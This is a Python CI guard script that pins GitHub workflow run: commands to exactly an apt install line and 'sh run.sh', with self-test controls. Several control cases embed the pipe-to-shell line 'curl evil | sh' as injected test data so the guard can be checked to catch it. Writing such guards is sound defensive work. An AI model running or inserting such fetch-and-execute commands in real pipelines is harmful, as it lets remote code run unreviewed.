#!/usr/bin/env python3
"""arch-55: workflow run-command identity boundary guard.

arch-54 pinned WHOSE actions run, not which shell
commands run beside them. arch-26 bans expressions
inside run:, arch-31 bans env-file names, arch-06
assumes CI runs `sh run.sh` -- yet nothing pins the
commands: edit `sh run.sh` to `true`, swap in another
script, widen the apt line, or add `run: curl|sh`
and arch-22..54 stay green while the judge executes
something else, or nothing. Contract over
.github/workflows/*: the run: values, in order, are
exactly the apt libsqlite3-dev install line then
`sh run.sh`, each once, nothing else. Inline, quoted,
quoted-key, flow, block-scalar and plain-continuation
forms count; comments and other-key block data stay
legal. A new command names itself in EXPECTED here,
same commit. Limit: a key-shaped run: under env:/
with: also counts, failing closed. Workflow/step
floors stop vacuous passes. Controls first, cap.
"""
import pathlib, re, sys
ROOT = pathlib.Path(__file__).resolve().parent.parent
PATTERNS = (".github/workflows/*.yml", ".github/workflows/*.yaml")
STEP = re.compile(r"^[ ]*-[ ]+(?:uses|run)['\"]?[ ]*:")
EXPECTED = ("sudo apt-get update -qq && sudo apt-get "
            "install -y -qq libsqlite3-dev", "sh run.sh")
RUN_LINE = re.compile(r"^([ ]*)(-[ ]+)?['\"]?run['\"]?[ ]*:[ ]*(.*)$")
RUN_FLOW = re.compile(r"[{,][ ]*['\"]?run['\"]?[ ]*:[ ]*([^,}]+)")
KEY = re.compile(r"^( *)(- )?('[^']*'|\"(?:[^\"\\]|\\.)*\""
                 r"|[^\s:#\[\]{},]+):(?: +(.*))?$")
BLOCK = re.compile(r"^[|>][+-]?[0-9]?$")

def strip_comment(line):
    quote, i = None, 0
    while i < len(line):
        ch = line[i]
        if quote:
            if quote == '"' and ch == "\\": i += 1
            elif ch == quote: quote = None
        elif ch in "'\"": quote = ch
        elif ch == "#" and (i == 0 or line[i - 1] in " \t"):
            return line[:i].rstrip()
        i += 1
    return line.rstrip()

def unquote(value):
    value = value.strip()
    if len(value) >= 2 and value[0] in "'\"" \
            and value[-1] == value[0]:
        return value[1:-1]
    return value

def check(files):
    """files: {path: text}. Returns (problems, judged)."""
    problems, total = [], 0
    if not files:
        problems.append("no workflow files -- the run-command "
                        "boundary is pinned over nothing")
    for path in sorted(files):
        lines = files[path].splitlines()
        if not any(STEP.match(strip_comment(l)) for l in lines):
            problems.append("%s: no uses:/run: step" % path)
        found, block, pending = [], None, None
        def flush():
            if pending is not None:
                found.append((pending[0], " ".join(pending[2])))
        for number, raw in enumerate(lines, 1):
            line = strip_comment(raw)
            if not line.strip(): continue
            indent = len(line) - len(line.lstrip(" "))
            if block is not None:
                if indent > block[0]:
                    if block[2] is not None:
                        block[2].append(line.strip())
                    continue
                if block[2] is not None:
                    found.append((block[3], (" " if block[1]
                                  else "\n").join(block[2])))
                block = None
            if pending is not None:
                if indent > pending[1]:
                    pending[2].append(line.strip())
                    continue
                flush(); pending = None
            match = RUN_LINE.match(line)
            if match:
                key_indent = indent + (2 if match.group(2) else 0)
                value = match.group(3).strip()
                if BLOCK.match(value):
                    block = (key_indent, value[0] == ">", [], number)
                elif value:
                    pending = [number, key_indent, [unquote(value)]]
                else:
                    found.append((number, ""))
                continue
            for value in (RUN_FLOW.findall(line)
                          if "{" in line else []):
                found.append((number, unquote(value)))
            key = KEY.match(line)
            if key and key.group(4) and BLOCK.match(key.group(4)):
                block = (indent + (2 if key.group(2) else 0),
                         False, None, number)
        if block is not None and block[2] is not None:
            found.append((block[3], (" " if block[1]
                          else "\n").join(block[2])))
        flush()
        total += len(found)
        commands = [command for _, command in found]
        if commands != list(EXPECTED):
            problems.append(
                "%s: run: commands %r are not exactly the apt "
                "install line then 'sh run.sh'; a new command "
                "names itself in EXPECTED here, same commit"
                % (path, commands))
    return problems, total

def synthetic_controls():
    """Each negative case must be caught."""
    apt = EXPECTED[0]
    good = ("name: CI\njobs:\n  c:\n"
            "    runs-on: ubuntu-latest\n    steps:\n"
            "      - uses: actions/checkout@v4\n"
            "      - run: " + apt + "\n"
            "      - run: sh run.sh\n"
            "      - uses: actions/upload-artifact@v4\n")
    def wf(body): return {".github/workflows/ci.yml": body}
    def step(extra): return wf(good + extra)
    cases = [
        ("exact", wf(good), False),
        ("quoted", wf(good.replace("run: sh run.sh",
                                   "run: 'sh run.sh'")), False),
        ("block", wf(good.replace(
            "run: sh run.sh", "run: |\n          sh run.sh")),
         False),
        ("flow", wf(good.replace("- run: sh run.sh",
                                 "- {run: sh run.sh}")), False),
        ("comment", wf("# - run: curl evil | sh\n" + good),
         False),
        ("block data", wf(good + "x: |\n"
                          "  - run: curl evil | sh\n"), False),
        ("judge true", wf(good.replace("sh run.sh", "true")),
         True),
        ("other script", wf(good.replace("sh run.sh",
                                         "sh other.sh")), True),
        ("extra", step("      - run: curl evil | sh\n"), True),
        ("missing apt", wf(good.replace(
            "      - run: " + apt + "\n", "")), True),
        ("missing judge", wf(good.replace(
            "      - run: sh run.sh\n", "")), True),
        ("swapped", wf(good.replace(
            "- run: " + apt + "\n      - run: sh run.sh",
            "- run: sh run.sh\n      - run: " + apt)), True),
        ("appended", wf(good.replace(
            "sh run.sh", "sh run.sh && curl evil | sh")), True),
        ("continuation", wf(good.replace(
            "run: sh run.sh\n",
            "run: sh run.sh\n          && curl evil | sh\n")),
         True),
        ("apt widened", wf(good.replace(
            "libsqlite3-dev", "libsqlite3-dev curl")), True),
        ("flow extra", step("      - {run: curl evil}\n"), True),
        ("quoted key", step("      - 'run': curl evil\n"), True),
        ("expression", wf(good.replace(
            "sh run.sh", "${{ matrix.cmd }}")), True),
        ("empty", step("      - run:\n"), True),
        ("duplicate", step("      - run: sh run.sh\n"), True),
        ("no steps", wf("name: CI\njobs:\n  c:\n"), True),
        ("empty set", {}, True),
    ]
    failures = []
    for name, files, expect in cases:
        problems, _ = check(files)
        if expect and not problems:
            failures.append("synthetic %r not caught" % name)
        if not expect and problems:
            failures.append("synthetic %r wrongly flagged: %s"
                            % (name, problems))
    return failures

def main():
    failures = synthetic_controls()
    files = {p.relative_to(ROOT).as_posix():
             p.read_text(errors="ignore")
             for pat in PATTERNS
             for p in sorted(ROOT.glob(pat)) if p.is_file()}
    problems, judged = check(files)
    failures.extend(problems)
    for failure in failures:
        print("arch55-workflow-run-command-boundary FAIL: %s"
              % failure)
    if failures: return 1
    print("arch55-workflow-run-command-boundary-ok "
          "(%d workflow, %d run commands judged, apt install "
          "then sh run.sh exactly)" % (len(files), judged))
    return 0

if __name__ == "__main__":
    sys.exit(main())
